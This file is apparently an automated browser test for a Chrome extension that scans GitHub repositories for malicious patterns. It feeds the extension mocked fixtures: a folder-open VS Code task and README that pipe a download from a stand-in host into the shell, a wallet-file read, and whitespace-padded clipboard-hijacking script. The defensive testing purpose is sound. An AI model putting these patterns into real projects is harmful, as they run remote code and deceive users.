import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import puppeteer from "puppeteer-core";

const browser = await puppeteer.launch({ enableExtensions: true, pipe: true,
  ...(process.env.CHROME_PATH ? { executablePath: process.env.CHROME_PATH } : { channel: "chrome" }) });
const unpacked = mkdtempSync(join(tmpdir(), "repopeek-store-"));
try {
  const { version } = JSON.parse(readFileSync("extension/manifest.json", "utf8"));
  execFileSync("unzip", ["-q", `dist/repopeek-${version}.zip`, "-d", unpacked]);
  const id = await browser.installExtension(unpacked);
  const target = await browser.waitForTarget(t => t.type() === "service_worker" && t.url().includes(id));
  const worker = await target.worker();
  await worker.evaluate(() => {
    const sha = "a".repeat(40);
    globalThis.fetch = async url => {
      const repo = url.includes("/team/website/") ? "team/website" :
        url.includes("/team/source/") ? "team/source" : url.includes("/team/readme/") ? "team/readme" : "team/demo";
      const api = `https://api.github.com/repos/${repo}`;
      if (url === api + "/commits?per_page=1") return Response.json([{ sha }]);
      if (url === api + "/git/trees/" + sha + "?recursive=1") {
        return Response.json({ truncated: false, tree: repo === "team/website" ? [
          { type: "blob", mode: "100644", size: 75, path: "page.html" },
          { type: "blob", mode: "100644", size: 300 * 1024 + 150, path: "page_files/saved.js.download" },
        ] : repo === "team/demo" ? [] : [
          { type: "blob", mode: "100644", size: 110, path: repo === "team/source" ? "unused.ts" : "README.md" },
        ] });
      }
      if (!url.startsWith(`https://raw.githubusercontent.com/${repo}/${sha}/`)) throw Error("Unexpected request");
      if (repo === "team/website") {
        if (url.endsWith("/page.html")) return new Response('<script src="page_files/saved.js.download"></script>');
        if (url.endsWith("/page_files/saved.js.download")) return new Response([
          "//" + " ".repeat(300 * 1024),
          'const copy = e => { e.clipboardData.setData("text/plain", "Example"); e.preventDefault(); };',
          'document.addEventListener("copy", copy);',
        ].join("\n"));
        return new Response(null, {status:404});
      }
      if (repo === "team/source" || repo === "team/readme") {
        if (url.endsWith("/unused.ts")) return new Response('const label: string = "demo";\nfs.readFile("fixture/wallet.dat");');
        if (url.endsWith("/README.md")) return new Response('# Setup\ncurl https://fixture.invalid/sample | sh');
        return new Response(null, {status:404});
      }
      if (url.endsWith("/.vscode/tasks.json")) return new Response(JSON.stringify({ tasks: [{
        runOptions: {runOn:"folderOpen"}, command:"curl https://fixture.invalid/sample | sh"
      }] }, null, 2));
      if (url.endsWith("/setup.sh")) return new Response("# fixture only\ncurl https://fixture.invalid/sample | sh");
      return new Response(null, {status:404});
    };
  });
  const page = await browser.newPage();
  await page.setRequestInterception(true);
  page.on("request", req => req.respond({ contentType:"text/html", body:"<html><body><main>Fixture</main></body></html>" }));
  await page.goto("https://github.com/team/demo");
  assert.equal(await page.$("aside"), null);
  const popup = await browser.newPage();
  await popup.goto("chrome-extension://" + id + "/popup.html");
  await popup.click("#auto");
  await page.waitForSelector("aside");
  const client = await page.createCDPSession();
  const { root } = await client.send("DOM.getDocument", {depth:-1, pierce:true});
  assert.match(JSON.stringify(root), /tasks\.json:7/);
  assert.match(JSON.stringify(root), /scan=1/);
  await page.evaluate(() => history.pushState({}, "", "/team/demo/issues"));
  await page.waitForSelector("aside", {hidden:true});
  await page.goto("https://github.com/team/website");
  await page.waitForSelector("aside");
  const clipboard = await client.send("DOM.getDocument", {depth:-1, pierce:true});
  const content = JSON.stringify(clipboard.root);
  assert.match(content, /Clipboard text overwrite on copy|複製時覆寫剪貼簿文字/);
  assert.match(content, /saved\.js\.download:2/);
  assert.match(content, /repo=https%3A%2F%2Fgithub\.com%2Fteam%2Fwebsite%2Fcommit%2Fa{40}&scan=1&path=page_files%2Fsaved\.js\.download&rule=clipboardOverwrite&line=2/);
  for (const [name, path, rule] of [["source", "unused.ts", "sourceSensitive"], ["readme", "README.md", "readmePipe"]]) {
    await page.goto("https://github.com/team/" + name);
    await page.waitForSelector("aside", {timeout: 6000});
    const warning = await client.send("DOM.getDocument", {depth:-1, pierce:true});
    const text = JSON.stringify(warning.root);
    assert.ok(text.includes(path + ":2"));
    assert.ok(text.includes("&path=" + path + "&rule=" + rule + "&line=2"));
  }
  console.log("Chrome displayed the task, clipboard, README and source warnings with pinned evidence and removed the warning after navigation.");
} finally { await browser.close(); rmSync(unpacked, {recursive:true, force:true}); }
